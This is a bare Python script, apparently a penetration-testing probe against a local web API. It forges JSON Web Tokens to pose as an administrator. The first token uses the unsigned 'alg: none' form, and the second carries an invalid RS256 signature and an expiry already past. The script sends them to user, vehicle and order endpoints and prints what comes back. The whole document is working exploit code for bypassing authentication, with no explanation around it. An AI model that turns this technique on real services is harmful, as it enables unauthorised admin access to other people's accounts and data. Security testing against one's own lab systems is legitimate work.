import json, base64, urllib.request, urllib.error
BASE = "http://127.0.0.1:8888"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def get(path, token):
    req = urllib.request.Request(BASE + path, headers={"Authorization": "Bearer " + token, "Accept": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=15) as r: return r.status, r.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
hdr = b64u(json.dumps({"alg": "none"}, separators=(",", ":")).encode())
pay = b64u(json.dumps({"sub": "admin@example.com", "role": "admin"}, separators=(",", ":")).encode())
forged = hdr + "." + pay + "."
for path in ["/identity/api/v2/user/dashboard", "/identity/api/v2/vehicle/vehicles",
"/workshop/api/shop/orders/all?limit=30&offset=0"]:
    s, b = get(path, forged)
    print(path, "->", s, b[:200])
hdr2 = b64u(json.dumps({"alg": "RS256", "typ": "JWT"}, separators=(",", ":")).encode())
pay2 = b64u(json.dumps({"sub": "admin@example.com", "role": "admin", "iat": 1, "exp": 1}, separators=(",", ":")).encode())
forged2 = hdr2 + "." + pay2 + "." + b64u(b"assinatura-invalida-qualquer")
s, b = get("/identity/api/v2/user/dashboard", forged2)
print("RS256 assinatura aleatória + expirado ->", s, b[:200])
